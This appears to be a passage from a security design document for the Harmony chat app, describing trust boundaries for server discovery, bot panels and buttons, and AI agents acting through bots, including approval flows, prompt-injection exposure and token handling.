- **No auto-connect.** Even a single result is only listed. Connecting takes a click on its
  button.
- **The owner is shown.** Each result says "Your device", "Shared by <login>" or "Tagged", taken
  from `tailscale status` (the user a node belongs to, its tags and whether it was shared in from
  another tailnet). Everything that is not provably the user's own device gets a "Not your
  device" badge and the button reads "Connect anyway".
- **Same validation as manual entry.** The chosen address goes through the same normalization,
  https requirement and probe as a typed one, and the same per-origin capability is created only
  for the origin the user connects to.
- **Text only.** Host names and logins come from other devices and are inserted as text, never
  as markup.

Disconnecting and forgetting servers never clear cookies or local storage, so another server
cannot inherit another's data and the user keeps their own; the stored per-origin data stays tied
to its origin by the webview.

### Residual risk

- The configured server is trusted with `notify`, `set_badge`, the window title bar commands and
  `disconnect_server`. A compromised server can show notifications with text of its choosing, set
  the badge and minimize, maximize, hide or close the window. It cannot run code, read files or
  navigate the app to another site.
- The "Not your device" warning depends on what Tailscale reports. A device the user does not
  control but that belongs to their own login (a shared computer, a malware-infected laptop) is
  shown as "Your device".
- WebView2, WebKit and WebKitGTK are updated by the operating system. The app inherits their
  vulnerabilities and their sandbox.
- Installers are not code-signed yet (no Authenticode or Apple certificate), so a user cannot
  verify the publisher from the OS prompt. Updates are verified against the minisign public key
  in the app, which protects the update channel but not the first download, so download installers only from the
  project's releases page.
- The updater private key lives in GitHub Actions secrets and on the maintainer's machine; whoever
  holds it can ship an update to every installed app.

## Panels and buttons

**Why views are declarative.** A bot is code Harmony does not control, and a panel is shown to
everyone in a channel. If a bot could ship HTML, CSS, an iframe or a script, it would run in the
origin of the signed-in user, where it could use the user's session (the proxy identity and the
same-origin API) to act as them. So a panel is data: a closed set of block types with size limits,
validated by one zod schema on the server (`PanelView`) and rendered by Harmony's own components.
Text is rendered as text or through the existing safe Markdown component; colors come from theme
tokens and the chart palette, never from the bot; there are no image or link URLs in the blocks.
A view is at most 64 KiB, a channel holds at most 20 panels, and a bot may write at most
`PANEL_RATE_MAX` times per window.

**Who may publish.** Only a bot with the `panels.write` scope that is a member of the guild and
holds `send_messages` in the channel, and only to panels it owns (the key is per bot). People cannot
use the publishing routes. Pinning and deleting a panel need `manage_channels` or being the
channel's creator.

**Button authorization.** A button is not a capability: the client may show a button as disabled,
but the server decides on every click. It checks that the caller is in the channel, that the button
exists in the panel or message _as it is now_ (a stale click on a removed button is refused), and
the button's `requiredPermission` through the permission service. A bot cannot name a permission to
grant itself anything; the key only restricts who may click. Clicks use the interaction pipeline of
slash commands: the request to the bot is signed, goes through the SSRF-guarded fetch, and has a
deadline; the interaction token only lets the bot answer that click. The bot's `update_panel`
answer can only replace the panel the click came from, and is validated like any other write.
Buttons on messages can only be set by bots, never by people. Residual risk: the bot sees the
clicking user's id, login and display name, as it does for slash commands.

## Agents

The [agent hub](../agents.md) lets an AI agent act through a bot. What it adds to the trust model, and what it does not:

- **No new authority for bots.** An approval is a message with buttons; the decision is a human-only `POST /api/interactions/actions` checked against the button's `requiredPermission` for the clicker (default `manage_messages`), exactly as for any button. A bot cannot press its own buttons, and the MCP process learns who clicked only from the signed-in identity the server put in the interaction.
- **Chat is prompt-injection surface.** Anything an agent reads from a channel can try to instruct it. Harmony cannot prevent that; it makes the consequence reviewable: side effects go behind an approval a permitted person decides, with the permission enforced by the server rather than by the agent.
- **Approvals show claims.** The message states what the agent says it will do. The Claude Code hook shows the actual command, so it is the stronger integration; an MCP agent can misdescribe an action.
- **Cancel is cooperative.** It tells the agent to stop through tool results. The hard stop is token rotation or removing the bot from the server.
- **Loop and flood limits.** Bot-to-bot reply chains are capped (`BOT_MAX_HOPS`) and a channel's bot-to-bot traffic is budgeted (`BOT_BUDGET_MAX`), both enforced on the bot path of the message service with Redis, so a pair of agents cannot ping-pong indefinitely. This bounds accidents, not a malicious bot that alternates with a person's message.
- **Disclosure.** Approval text, run panels and hook notifications are visible to the whole channel; the hook withholds prompt and reply text by default.
- **Token handling.** The hook and MCP server read the token from the environment, send it only as the `Authorization` header and never print it; see the package README for where to keep it.

### Agent control room (local daemon)

`harmony-agentd` is a local process, not a server component. Its authority is the bot's, and the permission checks on Approve, Deny, Stop, Pause and notes are the server's (`requiredPermission` on the panel buttons, enforced by `POST /api/interactions/actions`, which refuses bots). The daemon's unix socket is mode 600 in a mode-700 directory, so only the same user can send it events; it has no operation that returns the token. The token comes from `HARMONY_BOT_TOKEN_FILE` (refused unless only the owner can read it), so it need not appear in a Claude Code settings file. What the daemon posts is limited to what tool calls are for, relative paths, redacted commands and, only if the person chose so, prompts and the end of answers; file contents and edit text are not sent to it. Stop is a refusal of tool calls (`permissionDecision: "deny"`), never a `block` on `Stop` or `SubagentStop`. Steering notes are chat text that reaches the model as context: they are untrusted, attributed and capped, and they cannot approve anything. Whoever may approve can let Claude Code run a command on the computer of the person who connected it, so `manage_messages` in that channel is a strong permission; the Connect page says so. Details: [agents.md](../agents.md#control-room-threat-model).

The **Connect Claude Code** page adds one public endpoint, `POST /api/agent-setup/redeem`. Its credential is a one-time code of 256 random bits, valid for 15 minutes, of which only the hash is kept (Redis). Only the owner of a bot can make a code, for a dashboard channel both can see, and a bot has one at a time. Redeeming is an atomic read and delete, so of two attempts one gets the token. It rotates the bot's token, so no token is stored to be handed out later. The pasted line also runs a script that Harmony itself serves under `/agent/`: a person who runs it trusts their Harmony server with their computer, as they do with the desktop app.
